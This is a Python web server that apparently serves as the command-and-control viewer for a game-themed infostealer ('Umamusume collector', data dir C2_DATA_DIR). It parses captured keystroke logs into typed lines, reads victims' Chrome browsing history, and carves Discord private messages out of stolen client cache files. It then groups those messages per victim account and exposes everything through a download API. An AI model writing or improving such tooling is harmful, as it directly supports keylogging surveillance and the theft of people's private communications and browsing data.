#!/usr/bin/env python3
"""Umamusume collector viewer API + static frontend server.

Env: C2_DATA_DIR (default /data/collected), WEB_PORT (default 8081),
STATIC_DIR (default /app/static).
"""
import gzip
import json
import os
import re
import sqlite3
import threading
import time
import zipfile
import zlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import quote, unquote, urlparse

try:
    import brotli  # optional; only needed for brotli-encoded cache bodies
except Exception:  # pragma: no cover
    brotli = None

OUT = os.environ.get("C2_DATA_DIR", "/data/collected")
PORT = int(os.environ.get("WEB_PORT", "8081"))
STATIC_DIR = os.environ.get("STATIC_DIR", "/app/static")
MAX_PREVIEW = 512 * 1024
JS_DIR = STATIC_DIR
if not os.path.isfile(os.path.join(JS_DIR, "index.html")):
    alt = os.path.join(STATIC_DIR, "client")
    if os.path.isfile(os.path.join(alt, "index.html")):
        JS_DIR = alt

_cache = {}
_cache_lock = threading.Lock()
_merged_cache = {"sig": None, "data": None}
_merged_lock = threading.Lock()


def cached(key, fn):
    with _cache_lock:
        if key in _cache:
            return _cache[key]
    val = fn()
    with _cache_lock:
        _cache[key] = val
    return val


def endpoint_of(name):
    parts = name.split("_")
    ep = re.sub(r"[^a-z]", "", parts[-1].lower()) if len(parts) > 1 else "other"
    return ep or "other"


def safe_name(raw):
    name = unquote(raw)
    if not name or "/" in name or "\\" in name or name in (".", ".."):
        return None
    if os.path.basename(name) != name:
        return None
    path = os.path.join(OUT, name)
    try:
        if os.path.commonpath([os.path.realpath(OUT), os.path.realpath(path)]) != os.path.realpath(OUT):
            return None
    except ValueError:
        return None
    return name


def list_files(out_dir=None):
    base = out_dir or OUT
    files = []
    total = 0
    try:
        entries = list(os.scandir(base))
    except FileNotFoundError:
        entries = []
    for entry in entries:
        try:
            if not entry.is_file():
                continue
            st = entry.stat()
        except OSError:
            continue
        files.append({
            "name": entry.name,
            "size": st.st_size,
            "mtime": st.st_mtime,
            "endpoint": endpoint_of(entry.name),
        })
        total += st.st_size
    files.sort(key=lambda f: (f["mtime"], f["name"]), reverse=True)
    return files, total


KEY_RE = re.compile(r"(\d{4}-\d{2}-\d{2}T\S+?)\|(.*?)\|(\d+)\r?\n", re.S)


def parse_keystrokes(path):
    text = open(path, "rb").read().decode("utf-8", errors="replace")
    entries = []
    lines = []
    cur = []
    cur_start = None
    cur_hwnd = None
    for m in KEY_RE.finditer(text):
        iso, key, hwnd = m.group(1), m.group(2), m.group(3)
        try:
            ms = int(time.mktime(time.strptime(iso[:19], "%Y-%m-%dT%H:%M:%S")) * 1000)
        except Exception:
            ms = 0
        entries.append({"ts": ms, "iso": iso, "key": key, "hwnd": hwnd})
        if key in ("[ENTER]\n", "[ENTER]"):
            if cur or cur_start is not None:
                lines.append({"ts": cur_start or ms, "text": "".join(cur), "hwnd": cur_hwnd or hwnd})
            cur = []
            cur_start = None
            cur_hwnd = None
        else:
            if cur_start is None:
                cur_start = ms
                cur_hwnd = hwnd
            cur.append(key)
    if cur:
        lines.append({"ts": cur_start or 0, "text": "".join(cur), "hwnd": cur_hwnd or ""})
    return {
        "kind": "keystrokes",
        "entries": entries,
        "lines": lines,
        "key_count": len(entries),
        "line_count": len(lines),
    }


def parse_browserhist(path):
    con = sqlite3.connect(f"file:{path}?mode=ro", uri=True)
    con.row_factory = sqlite3.Row
    try:
        rows = con.execute(
            "select url, title, visit_count, last_visit_time from urls "
            "order by last_visit_time desc limit 2000"
        ).fetchall()
    finally:
        con.close()
    visits = []
    for r in rows:
        chrome_us = r["last_visit_time"] or 0
        ts = int(chrome_us / 1000) - 11644473600000 if chrome_us else 0
        visits.append({
            "title": r["title"] or r["url"] or "",
            "url": r["url"] or "",
            "visit_count": r["visit_count"] or 0,
            "ts": ts,
        })
    return {"kind": "browserhist", "visits": visits, "count": len(visits)}


def _read_stream(files, addr, size):
    if not addr or not size:
        return b""
    ft = (addr & 0x70000000) >> 28
    if ft == 0:
        fn = f"f_{addr & 0x0FFFFFFF:06x}"
        data = files.get(fn)
        return data[:size] if data else b""
    fn = f"data_{(addr & 0x00FF0000) >> 16}"
    block = addr & 0xFFFF
    bs = {2: 256, 3: 1024, 4: 4096}.get(ft)
    data = files.get(fn)
    if bs is None or data is None:
        return b""
    off = 8192 + block * bs
    return data[off:off + size]


def _decode_body(body):
    if body[:2] == b"\x1f\x8b":
        try:
            return gzip.decompress(body)
        except Exception:
            pass
    if body[:1] in (b"{", b"["):
        return body
    try:
        return zlib.decompress(body)
    except Exception:
        pass
    if brotli is not None:
        try:
            return brotli.decompress(body)
        except Exception:
            pass
    return body


DISCORD_URL_RE = re.compile(rb"1/0/(https://discord\.com/api/[^\x00]{4,400})")


def _dc_message(msg, channel_id, messages):
    if not isinstance(msg, dict) or "id" not in msg or "content" not in msg:
        return
    msg_id = msg.get("id")
    if msg_id is None or str(msg_id) == "":
        return
    raw_author = msg.get("author")
    author = raw_author if isinstance(raw_author, dict) else {}
    avatar = author.get("avatar")
    uid = str(author.get("id") or "")
    raw_attachments = msg.get("attachments")
    raw_embeds = msg.get("embeds")
    entry = {
        "id": str(msg_id),
        "channel_id": str(channel_id),
        "author": author.get("global_name") or author.get("username") or "unknown",
        "username": author.get("username") or "",
        "author_id": uid,
        "avatar_url": f"https://cdn.discordapp.com/avatars/{uid}/{avatar}.png?size=64" if uid and avatar else None,
        "content": msg.get("content") or "",
        "timestamp": str(msg.get("timestamp") or ""),
        "attachments": [
            {
                "filename": a.get("filename"),
                "size": a.get("size"),
                "url": a.get("url"),
                "content_type": a.get("content_type"),
            }
            for a in (raw_attachments if isinstance(raw_attachments, list) else [])
            if isinstance(a, dict)
        ],
        "embeds": [
            {
                "title": e.get("title"),
                "description": e.get("description"),
                "url": e.get("url"),
                "provider": (e.get("provider") or {}).get("name") if isinstance(e.get("provider"), dict) else None,
            }
            for e in (raw_embeds if isinstance(raw_embeds, list) else [])
            if isinstance(e, dict)
        ],
        "edited": bool(msg.get("edited_timestamp")),
    }
    messages[entry["id"]] = entry


def parse_discord(path):
    messages = {}
    channels = {}
    files = {}
    try:
        z = zipfile.ZipFile(path)
    except (zipfile.BadZipFile, OSError):
        return parse_generic(path)
    history_blobs = []
    channel_names = {}
    owner = None
    with z:
        for info in z.infolist():
            if info.is_dir():
                continue
            norm = info.filename.replace("\\", "/")
            base = norm.rsplit("/", 1)[-1]
            if "/cache/" in ("/" + norm.lower()) and (base.startswith("data_") or base.startswith("f_")):
                try:
                    files[base] = z.read(info)
                except Exception:
                    pass
            elif base.startswith("history_") and base.endswith(".json"):
                try:
                    history_blobs.append((base, z.read(info)))
                except Exception:
                    pass
            elif base == "channels.json":
                try:
                    parsed_names = json.loads(z.read(info).decode("utf-8-sig"))
                    if isinstance(parsed_names, dict):
                        channel_names = {str(k): str(v) for k, v in parsed_names.items() if v}
                except Exception:
                    pass
            elif base == "me.json":
                try:
                    parsed_me = json.loads(z.read(info).decode("utf-8-sig"))
                    if isinstance(parsed_me, dict) and (parsed_me.get("id") or parsed_me.get("username") or parsed_me.get("author")):
                        owner = {
                            "id": str(parsed_me.get("id") or parsed_me.get("username") or parsed_me.get("author")),
                            "author": str(parsed_me.get("author") or parsed_me.get("global_name") or parsed_me.get("username") or "unknown"),
                            "username": str(parsed_me.get("username") or ""),
                            "avatar_url": parsed_me.get("avatar_url") or None,
                        }
                except Exception:
                    pass
    for fn, data in list(files.items()):
        if not fn.startswith("data_"):
            continue
        seen = set()
        for m in DISCORD_URL_RE.finditer(data):
            url = m.group(1).decode("ascii", "replace")
            if "/messages" not in url or url in seen:
                continue
            start = m.start() - 96
            if start < 0 or start + 72 > len(data):
                continue
            try:
                sizes = [int.from_bytes(data[start + 40 + i * 4:start + 44 + i * 4], "little") for i in range(4)]
                addrs = [int.from_bytes(data[start + 56 + i * 4:start + 60 + i * 4], "little") for i in range(4)]
            except Exception:
                continue
            body = _decode_body(_read_stream(files, addrs[1], sizes[1]))
            try:
                j = json.loads(body.decode("utf-8-sig"))
            except Exception:
                continue
            seen.add(url)
            items = j if isinstance(j, list) else [j]
            cm = re.search(r"/channels/(\d+)/messages", url)
            channel_id = cm.group(1) if cm else "unknown"
            for msg in items:
                _dc_message(msg, channel_id, messages)
    for base, blob in history_blobs:
        try:
            items = json.loads(blob.decode("utf-8-sig"))
        except Exception:
            continue
        if isinstance(items, dict):
            items = items["messages"] if isinstance(items.get("messages"), list) else [items]
        if not isinstance(items, list):
            continue
        m = re.search(r"history_(\d+)", base)
        fallback_ch = m.group(1) if m else "unknown"
        for msg in items:
            ch = str((msg or {}).get("channel_id") or fallback_ch) if isinstance(msg, dict) else fallback_ch
            _dc_message(msg, ch, messages)
    mslist = sorted(messages.values(), key=lambda x: (x["timestamp"] or "", x["id"]))
    channels = {}
    for msg in mslist:
        channels[msg["channel_id"]] = channels.get(msg["channel_id"], 0) + 1
        if msg["channel_id"] in channel_names:
            msg["channel_name"] = channel_names[msg["channel_id"]]
    result = {
        "kind": "discordzip",
        "messages": mslist,
        "channels": channels,
        "channel_names": {cid: channel_names[cid] for cid in channels if cid in channel_names},
        "message_count": len(mslist),
        "cache_files": len(files),
    }
    if owner is not None:
        result["owner"] = owner
    return result


def _author_key(msg):
    return str(msg.get("author_id") or msg.get("username") or msg.get("author") or "")


def _infer_owner_key(snap):
    owner = snap.get("owner")
    if isinstance(owner, dict) and owner.get("id"):
        return str(owner["id"])
    msgs = snap.get("messages") or []
    ch_names = snap.get("channel_names") or {}
    channels_by_author = {}
    counts_by_author = {}
    names_match_peer = {}
    for m in msgs:
        ak = _author_key(m)
        if not ak:
            continue
        cid = m.get("channel_id") or ""
        channels_by_author.setdefault(ak, set()).add(cid)
        counts_by_author[ak] = counts_by_author.get(ak, 0) + 1
        cname = str(ch_names.get(cid) or "").strip().lower()
        if cname and "," not in cname:
            a_norm = str(m.get("author") or "").strip().lower()
            u_norm = str(m.get("username") or "").strip().lower()
            if a_norm == cname or u_norm == cname:
                names_match_peer[ak] = names_match_peer.get(ak, 0) + 1
    if not channels_by_author:
        return None
    candidates = []
    for ak, chs in channels_by_author.items():
        # Prefer authors across the most channels, then NOT matching 1:1 peer names, then most messages
        peer_hits = names_match_peer.get(ak, 0)
        candidates.append((len(chs), -peer_hits, counts_by_author.get(ak, 0), ak))
    candidates.sort(reverse=True)
    return candidates[0][3]


def get_merged_chats(out_dir=None):
    base = out_dir or OUT
    files, _ = list_files(base)
    dc_files = [f for f in files if f["endpoint"] == "discordzip"]
    sig = (os.path.realpath(base), tuple((f["name"], f["mtime"], f["size"]) for f in dc_files))
    with _merged_lock:
        if _merged_cache["sig"] == sig and _merged_cache["data"] is not None:
            return _merged_cache["data"]

    snaps = []
    for f in dc_files:
        full = os.path.join(base, f["name"])
        try:
            res = cached(("dc", base, f["name"], f["mtime"], f["size"]), lambda p=full: parse_discord(p))
        except Exception:
            continue
        if res.get("kind") != "discordzip" or not res.get("message_count"):
            continue
        snaps.append((f["mtime"], f["name"], res))

    # Process oldest-first so newer snapshots win when merging channel_names
    snaps.sort(key=lambda item: (item[0], item[1]))

    known_owners = {}  # owner_id -> set of owned channel_ids
    assigned = []      # list of (owner_id, snap)
    deferred = []      # 1-channel snapshots without explicit owner

    for _, _, snap in snaps:
        has_owner = isinstance(snap.get("owner"), dict) and bool(snap["owner"].get("id"))
        ch_count = len(snap.get("channels") or {})
        if has_owner or ch_count >= 2:
            oid = _infer_owner_key(snap)
            if oid:
                known_owners.setdefault(oid, set()).update((snap.get("channels") or {}).keys())
                assigned.append((oid, snap))
        else:
            deferred.append(snap)

    for snap in deferred:
        snap_authors = {_author_key(m) for m in (snap.get("messages") or []) if _author_key(m)}
        snap_channels = set((snap.get("channels") or {}).keys())
        matched = None
        for oid, owned_chs in known_owners.items():
            if oid in snap_authors:
                matched = oid
                break
        if matched is None:
            for oid, owned_chs in known_owners.items():
                if snap_channels & owned_chs:
                    matched = oid
                    break
        if matched is None:
            matched = _infer_owner_key(snap)
        if matched:
            known_owners.setdefault(matched, set()).update(snap_channels)
            assigned.append((matched, snap))

    user_buckets = {}
    for oid, snap in assigned:
        bucket = user_buckets.get(oid)
        if bucket is None:
            bucket = {
                "messages": {},
                "channel_names": {},
                "snapshot_count": 0,
                "owner_profile": None,
            }
            user_buckets[oid] = bucket
        bucket["snapshot_count"] += 1
        if isinstance(snap.get("owner"), dict):
            bucket["owner_profile"] = dict(snap["owner"])
        for cid, cname in (snap.get("channel_names") or {}).items():
            if cname:
                bucket["channel_names"][cid] = cname
        for m in (snap.get("messages") or []):
            # Copy dict so we never mutate cached snapshot entries
            bucket["messages"][m["id"]] = dict(m)

    users = []
    by_user = {}
    for oid, bucket in user_buckets.items():
        mslist = sorted(bucket["messages"].values(), key=lambda x: (x.get("timestamp") or "", x.get("id") or ""))
        if not mslist:
            continue
        channels = {}
        channel_names = bucket["channel_names"]
        profile = bucket["owner_profile"] or {
            "id": oid,
            "author": oid,
            "username": "",
            "avatar_url": None,
        }
        last_ts = ""
        for m in mslist:
            cid = m["channel_id"]
            channels[cid] = channels.get(cid, 0) + 1
            if cid in channel_names:
                m["channel_name"] = channel_names[cid]
            ts = m.get("timestamp") or ""
            if ts > last_ts:
                last_ts = ts
            if _author_key(m) == oid:
                profile = {
                    "id": oid,
                    "author": m.get("author") or profile["author"],
                    "username": m.get("username") or profile["username"],
                    "avatar_url": m.get("avatar_url") if m.get("avatar_url") is not None else profile["avatar_url"],
                }
        merged_data = {
            "kind": "discordzip",
            "user_id": oid,
            "messages": mslist,
            "channels": channels,
            "channel_names": {cid: channel_names[cid] for cid in channels if cid in channel_names},
            "message_count": len(mslist),
            "snapshot_count": bucket["snapshot_count"],
        }
        by_user[oid] = merged_data
        users.append({
            "id": oid,
            "author": profile["author"],
            "username": profile["username"],
            "avatar_url": profile["avatar_url"],
            "channel_count": len(channels),
            "message_count": len(mslist),
            "snapshot_count": bucket["snapshot_count"],
            "last_ts": last_ts,
        })

    users.sort(key=lambda u: (u["last_ts"], u["id"]), reverse=True)
    result = {"users": users, "by_user": by_user}
    with _merged_lock:
        _merged_cache["sig"] = sig
        _merged_cache["data"] = result
    return result


def parse_generic(path):
    st = os.stat(path)
    with open(path, "rb") as f:
        data = f.read(MAX_PREVIEW + 1)
    truncated = len(data) > MAX_PREVIEW
    data = data[:MAX_PREVIEW]
    binary = b"\x00" in data[:8192]
    content = None
    if not binary:
        try:
            content = data.decode("utf-8")
        except UnicodeDecodeError:
            binary = True
    return {"kind": "generic", "size": st.st_size, "mtime": st.st_mtime, "binary": binary, "truncated": truncated, "content": content}


class Handler(BaseHTTPRequestHandler):
    def _send(self, status, body, ctype="application/json; charset=utf-8", extra=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Cache-Control", "no-store")
        if extra:
            for k, v in extra.items():
                self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _json(self, status, obj):
        self._send(status, json.dumps(obj))

    def do_HEAD(self):
        self.do_GET()

    def do_GET(self):
        path = urlparse(self.path).path
        if path == "/healthz":
            self._send(200, "ok", "text/plain; charset=utf-8")
            return
        if path == "/api/files":
            files, total = list_files()
            self._json(200, {"files": files, "total_size": total})
            return
        if path == "/api/chats/users":
            try:
                merged = get_merged_chats()
                self._json(200, {"users": merged["users"]})
            except Exception as e:
                self._json(500, {"error": str(e)})
            return
        if path.startswith("/api/chats/user/"):
            uid = unquote(path[len("/api/chats/user/"):])
            try:
                merged = get_merged_chats()
                data = merged["by_user"].get(uid)
                if data is None:
                    return self._json(404, {"error": "not found"})
                self._json(200, data)
            except Exception as e:
                self._json(500, {"error": str(e)})
            return
        if path.startswith("/api/keystrokes/"):
            name = safe_name(path[len("/api/keystrokes/"):])
            full = os.path.join(OUT, name) if name else None
            if not full or not os.path.isfile(full):
                return self._json(404, {"error": "not found"})
            try:
                st = os.stat(full)
                res = cached(("ks", name, st.st_mtime, st.st_size), lambda: parse_keystrokes(full))
                res.update({"file": name, "size": st.st_size, "mtime": st.st_mtime})
                self._json(200, res)
            except Exception as e:
                self._json(500, {"error": str(e)})
            return
        if path.startswith("/api/browserhist/"):
            name = safe_name(path[len("/api/browserhist/"):])
            full = os.path.join(OUT, name) if name else None
            if not full or not os.path.isfile(full):
                return self._json(404, {"error": "not found"})
            try:
                st = os.stat(full)
                res = cached(("bh", name, st.st_mtime, st.st_size), lambda: parse_browserhist(full))
                res.update({"file": name, "size": st.st_size, "mtime": st.st_mtime})
                self._json(200, res)
            except Exception as e:
                self._json(500, {"error": str(e)})
            return
        if path.startswith("/api/discord/"):
            name = safe_name(path[len("/api/discord/"):])
            full = os.path.join(OUT, name) if name else None
            if not full or not os.path.isfile(full):
                return self._json(404, {"error": "not found"})
            try:
                st = os.stat(full)
                res = cached(("dc", name, st.st_mtime, st.st_size), lambda: parse_discord(full))
                res.update({"file": name, "size": st.st_size, "mtime": st.st_mtime})
                self._json(200, res)
            except Exception as e:
                self._json(500, {"error": str(e)})
            return
        if path.startswith("/api/file/"):
            name = safe_name(path[len("/api/file/"):])
            full = os.path.join(OUT, name) if name else None
            if not full or not os.path.isfile(full):
                return self._json(404, {"error": "not found"})
            try:
                st = os.stat(full)
                res = cached(("gen", name, st.st_mtime, st.st_size), lambda: parse_generic(full))
                res.update({"file": name, "endpoint": endpoint_of(name)})
                self._json(200, res)
            except Exception as e:
                self._json(500, {"error": str(e)})
            return
        if path.startswith("/download/"):
            name = safe_name(path[len("/download/"):])
            full = os.path.join(OUT, name) if name else None
            if not full or not os.path.isfile(full):
                return self._send(404, "not found", "text/plain; charset=utf-8")
            try:
                with open(full, "rb") as f:
                    data = f.read()
            except OSError:
                return self._send(404, "not found", "text/plain; charset=utf-8")
            self._send(200, data, "application/octet-stream", {
                "Content-Disposition": f'attachment; filename="{quote(name)}"',
            })
            return
        # static frontend
        rel = path.lstrip("/") or "index.html"
        if ".." in rel.split("/"):
            return self._send(404, "not found", "text/plain; charset=utf-8")
        full = os.path.join(JS_DIR, rel)
        if not os.path.isfile(full):
            full = os.path.join(JS_DIR, "index.html")
        if not os.path.isfile(full):
            return self._send(404, "frontend not built", "text/plain; charset=utf-8")
        ctype = "application/octet-stream"
        if full.endswith(".html"):
            ctype = "text/html; charset=utf-8"
        elif full.endswith(".js"):
            ctype = "text/javascript; charset=utf-8"
        elif full.endswith(".css"):
            ctype = "text/css; charset=utf-8"
        elif full.endswith(".svg"):
            ctype = "image/svg+xml"
        elif full.endswith(".png"):
            ctype = "image/png"
        elif full.endswith(".ico"):
            ctype = "image/x-icon"
        elif full.endswith(".woff2"):
            ctype = "font/woff2"
        with open(full, "rb") as f:
            data = f.read()
        self._send(200, data, ctype)

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    try:
        os.makedirs(OUT, exist_ok=True)
    except OSError:
        pass  # read-only mount; the collector owns the directory
    srv = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    print(f"viewer listening on :{PORT}, reading {os.path.abspath(OUT)}/, static {JS_DIR}")
    srv.serve_forever()
